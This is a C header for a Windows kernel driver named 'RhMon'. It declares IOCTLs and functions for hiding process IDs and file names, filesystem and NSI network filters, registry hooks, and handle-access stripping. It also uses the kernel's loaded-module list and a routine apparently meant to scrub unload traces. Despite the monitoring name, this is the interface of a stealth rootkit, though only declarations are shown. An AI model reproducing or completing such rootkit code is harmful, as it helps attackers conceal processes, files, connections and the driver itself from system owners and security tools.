#pragma once
/* ntifs.h (not ntddk.h): PsLookupProcessByProcessId, IoThreadToProcess,
   IoGetLowerDeviceObject and the SetFlag/ClearFlag macros live there in the
   26100 WDK. Including ntddk.h first breaks ntifs.h with PEPROCESS
   redefinitions. */
#include <ntifs.h>
#include <ntstrsafe.h>

/* Exported by ntoskrnl but not declared in the 26100 headers. */
extern LIST_ENTRY PsLoadedModuleList;
#if !defined(_RTL_PC_TO_FILE_HEADER_DECLARED)
#define _RTL_PC_TO_FILE_HEADER_DECLARED
NTSYSAPI PVOID NTAPI RtlPcToFileHeader(PVOID PcValue, PVOID *BaseOfImage);
#endif

/* Process access masks are defined in um\winnt.h, not the km headers. */
#ifndef PROCESS_VM_OPERATION
#define PROCESS_VM_OPERATION        0x0008
#define PROCESS_VM_READ             0x0010
#define PROCESS_VM_WRITE            0x0020
#define PROCESS_QUERY_INFORMATION   0x0400
#endif

#define RHMON_DEVICE_NAME   L"\\Device\\RhMon"
#define RHMON_DOS_NAME      L"\\DosDevices\\RhMon"
#define RHMON_MAX_NAME      260
#define RHMON_MAX_TARGETS   128

#define RHMON_IOCTL(i) CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800 + (i), METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_RHMON_ENABLE      RHMON_IOCTL(1)
#define IOCTL_RHMON_ADD_PID     RHMON_IOCTL(2)
#define IOCTL_RHMON_DEL_PID     RHMON_IOCTL(3)
#define IOCTL_RHMON_ADD_FILE    RHMON_IOCTL(4)
#define IOCTL_RHMON_DEL_FILE    RHMON_IOCTL(5)
#define IOCTL_RHMON_STATE       RHMON_IOCTL(6)

typedef struct _RHMON_NAME { USHORT Length; WCHAR Buf[RHMON_MAX_NAME]; } RHMON_NAME, *PRHMON_NAME;

typedef struct _RHMON_STATE {
    ULONG Enabled, Pids, Files, DirHits, NsiHits, ObStrips, LinksOffset, Calibrated;
} RHMON_STATE, *PRHMON_STATE;

/* Not exposed by ntddk.h; layout is the documented loader entry (x64). Only
   InLoadOrderLinks / BaseDllName are touched. */
typedef struct _LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} LDR_DATA_TABLE_ENTRY, *PLDR_DATA_TABLE_ENTRY;

extern PDRIVER_OBJECT   g_DriverObj;
extern PDEVICE_OBJECT   g_FsFilter;
extern PDEVICE_OBJECT   g_NsiFilter;
extern ULONG            RhmonServiceIndex;

NTSTATUS RhmonInitHide(VOID);
VOID     RhmonTeardownHide(VOID);
NTSTATUS RhmonHidePid(ULONG pid);
NTSTATUS RhmonUnhidePid(ULONG pid);
NTSTATUS RhmonAddFile(PRHMON_NAME name);
NTSTATUS RhmonDelFile(PRHMON_NAME name);
BOOLEAN  RhmonPidHidden(ULONG pid);
BOOLEAN  RhmonNameHidden(PCUNICODE_STRING name);
VOID     RhmonGetState(PRHMON_STATE st);
VOID     RhmonBumpDir(VOID);
VOID     RhmonBumpNsi(VOID);
VOID     RhmonScrubUnloaded(VOID);

NTSTATUS RhmonInitFs(VOID);
VOID     RhmonTeardownFs(VOID);
NTSTATUS RhmonFsDispatch(PDEVICE_OBJECT dev, PIRP irp);

NTSTATUS RhmonInitNsi(VOID);
VOID     RhmonTeardownNsi(VOID);
NTSTATUS RhmonNsiDispatch(PDEVICE_OBJECT dev, PIRP irp);

NTSTATUS RhmonInitReg(VOID);
VOID     RhmonTeardownReg(VOID);
VOID     RhmonFindServiceIndex(VOID);
